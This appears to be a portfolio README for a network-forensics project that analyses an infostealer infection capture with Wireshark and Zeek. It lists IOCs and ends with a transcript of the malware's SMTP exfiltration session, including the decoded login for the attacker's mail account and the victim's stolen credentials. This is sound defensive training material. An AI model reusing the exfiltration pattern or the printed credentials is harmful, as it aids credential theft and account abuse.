# Network-Security-Analysis-using-Zeek-Wireshark

##  Project Overview
This project focuses on analyzing network traffic from a PCAP file to identify malicious activity, detect malware communication, and extract Indicators of Compromise (IOCs).  The analysis simulates real-world SOC (Security Operations Center) workflows using both packet-level and log-based techniques.

---

##  Dataset
- **File Name:** `2025-05-27-VIP-recovery-infection-traffic`

---

## Tools Used
- Wireshark – Packet-level network traffic analysis  
- Zeek – Log parsing and network security monitoring  

---

##  Analysis Workflow

### 1. Packet Analysis (Wireshark)
- Inspected raw network packets
- Identified victim IP: `10.5.27.101`
- Detected suspicious external IP: `5.2.84.41`
- Observed unusual SMTP communication

---

### 2. Log Analysis (Zeek)

#### DNS Logs:
Suspicious domains identified:
- `checkip.dyndns.org`
- `reallyfreegeoip.org`
- `api.telegram.org`

> These indicate IP discovery, geolocation tracking, and possible C2 communication.

---

#### SMTP Logs:
- Sender: `info@testeremarketim.com`
- Receiver: `phinametics247@gmail.com`
- Authentication: Successful login detected

---

##  Malware Findings

- Malware Identified: **Stub v4.4**
- Infection Method: Email-based delivery via SMTP
- Victim System:
  - PC Name: DESKTOP-WIN11
  - Location: Texas, USA
  - Email Client: Outlook

---

##  Data Exfiltration Evidence

The attacker exfiltrated:
- User credentials
- System information (IP, location, timezone)
- Application data (Outlook recovery)

Example:
Email: robert.deniro@who-r-u-2-me.net
Password: P@ssw0rd12345$

---

##  Indicators of Compromise (IOCs)

| Type        | Value |
|------------|------|
| Suspicious IP | 5.2.84.41 |
| Victim IP     | 10.5.27.101 |
| Domains       | checkip.dyndns.org, reallyfreegeoip.org, api.telegram.org |
| Email         | info@testeremarketim.com |
| Malware       | Stub v4.4 |

---

##  Skills Gained
- Network traffic analysis (PCAP)
- Threat detection using logs
- SMTP abuse detection
- Malware behavior analysis
- IOC extraction

---

##  Conclusion
This project demonstrates how attackers exploit legitimate protocols like SMTP for data exfiltration. By combining Wireshark and Zeek, we can effectively detect and investigate such threats.

---

## Proof-of-Concept ##

220-poine.alastyr.com ESMTP Exim 4.98 #2 Tue, 27 May 2025 22:32:50 +0300 
220-We do not authorize the use of this system to transport unsolicited, 
220 and/or bulk e-mail.

EHLO DESKTOP-WIN11PC
250-poine.alastyr.com Hello DESKTOP-WIN11PC [173.66.46.112]
250-SIZE 125829120
250-LIMITS MAILMAX=1000 RCPTMAX=50000
250-8BITMIME
250-PIPELINING
250-PIPECONNECT
250-AUTH PLAIN LOGIN
250-STARTTLS
250 HELP

AUTH login aW5mb0B0ZXN0ZXJlbWFya2V0aW0uY29t (info@testeremarketim.com)
334 UGFzc3dvcmQ6 (Password)
VGVzdGVyZTE0NTMq (Testere1453*)
235 Authentication succeeded

MAIL FROM: <info@testeremarketim.com>
250 OK
RCPT TO: <phinametics247@gmail.com>
250 Accepted
DATA
354 Enter message, ending with "." on a line by itself
MIME-Version: 1.0
From: info@testeremarketim.com
To: phinametics247@gmail.com
Date: 27 May 2025 19:32:48 +0000
Subject: Pc Name: user1 | / VIP Recovery \
Content-Type: text/plain; charset=us-ascii
Content-Transfer-Encoding: quoted-printable


PW | user1 | VIP Recovery=0D=0A =0D=0A=0D=0APC Name:DESKTOP-WIN11=
PC=0D=0ADate and Time: 5/27/2025 / 7:32:27 PM=0D=0AClient IP: 173=
..66.46.112=0D=0A=0D=0ACountry Name: United States=0D=0ACountryCod=
e: US=0D=0ARegion Name: Texas=0D=0ARegion Code: TX=0D=0ACity: Bro=
wnsville=0D=0ATimeZone: America/Chicago=0D=0ALatitude: 26.9013=0D=0A=
Longitude: -97.2949=0D=0AStub Version: 4.4=0D=0A=0D=0A=0D=0A-----=
--- / VIP Recovery \ --------=0D=0ARecovered From: Outlook=0D=0AU=
RL: mail.who-r-u-2-me.net=0D=0AE-Mail: robert.deniro@who-r-u-2-me=
.net=0D=0APSWD: P@ssw0rd12345$=3D=0D=0A--------------------------=
-------=0D=0A =0D=0A=0D=0A=0D=0A=0D=0A=0D=0A---------------------=
----------------------------- .
250 OK id=1uK02e-0000000GWwt-0byf
QUIT
221 poine.alastyr.com closing connection


---

##  Author
**Abhijeet Mahendrakar**  
Cybersecurity Enthusiast | SOC Analyst Aspirant
